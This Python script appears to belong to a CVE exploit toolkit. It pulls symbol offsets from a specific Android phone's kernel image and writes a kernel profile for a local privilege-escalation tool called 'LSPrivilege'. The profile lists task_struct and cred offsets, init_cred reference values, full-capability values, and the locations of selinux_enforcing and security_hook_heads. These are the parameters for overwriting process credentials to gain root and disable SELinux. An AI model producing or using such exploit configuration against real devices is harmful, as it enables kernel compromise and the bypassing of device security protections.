import sys
sys.path.insert(0, r"<CVE_TOOLKIT>")
import pi_verify as P
raw=open(r"<CVE_TOOLKIT>\Image.bin","rb").read()
img,size,syms=P.recover(raw, verbose=False)
B=syms.base; ic=syms.off("init_cred"); c=img[ic:ic+0xc0]
def sgn(v): return v-(1<<64) if v>=(1<<63) else v
vals=dict(
 it=syms.off("init_task"), ic=ic, ez=syms.off("empty_zero_page"),
 rtg=syms.off("root_task_group"), se=syms.off("selinux_state"),
 sbs=syms.off("selinux_blob_sizes"), shh=syms.off("security_hook_heads"),
 sn=syms.off("nfulnl_logger"), sl=syms.off("loggers"), sb=syms.off("sysctl_bootid"),
 r0=sgn(P.u64(c,128)), r1=sgn(P.u64(c,136)), r2=sgn(P.u64(c,144)))
for k,v in vals.items(): print("%-4s %d  (0x%x)"%(k,v,v))
conf = open(r"<CVE_TOOLKIT>\5.10.198-android12-9-00016-g26d1d5093064-ab11282459.conf","w",encoding="utf-8",newline="\n")
conf.write(f'''# LSPrivilege kernel profile - ZTE A41 Ultra flashed with nubia Z40 Pro base
# MyOS14.0.11_NX701J / CN_P898A11 / P898A11, Android 14, SM8450 (waipio)
# release 5.10.198-android12-9-00016-g26d1d5093064-ab11282459
# PI offsets derived by disassembly of this device own Image.bin (see report 2026-12-14)
release = "5.10.198-android12-9-00016-g26d1d5093064-ab11282459"
schema_version = 1
kernel_major = 5
recommend_shizuku = 0
kernel_phys_load = 2818572288
kernel_phys_offset = 2147483648
route {{
  select_stack {{
    waiter_shift = -2
  }}
}}
fallback {{
  to = "none"
}}
kernelsnitch {{
  collisions = 4
  mm_struct_sz = 1280
}}
task_struct {{
  prio = 132
  normal_prio = 140
  sched_task_group = 784
  pi_lock = 2156
  pi_waiters = 2176
  pi_top_task = 2192
  pi_blocked_on = 2200
  pid = 1480
  tgid = 1484
  atomic_flags = 1424
  real_cred = 1912
  cred = 1920
  comm = 1936
  tasks = 1224
  seccomp = 2120
}}
cred {{
  copy_size = 168
  usage_offset = 0
  usage_value = 1
  caps_offset = 40
  caps_count = 5
  caps_value = -1
  ref_count = 3
  ref0_offset = 128
  ref0_image = {vals['r0']}
  ref1_offset = 136
  ref1_image = {vals['r1']}
  ref2_offset = 144
  ref2_image = {vals['r2']}
  ref3_offset = null
  ref3_image = null
}}
offset {{
  init_task = {vals['it']}
  init_cred = {ic}
  empty_zero_page = {vals['ez']}
  root_task_group = {vals['rtg']}
  selinux_enforcing = {vals['se']}
  selinux_blob_sizes = {vals['sbs']}
  security_hook_heads = {vals['shh']}
  slide_nfulnl_logger = {vals['sn']}
  slide_loggers_0_1 = {vals['sl']}
  slide_boot_id = {vals['sb']}
}}
''')
conf.close()
print("written")
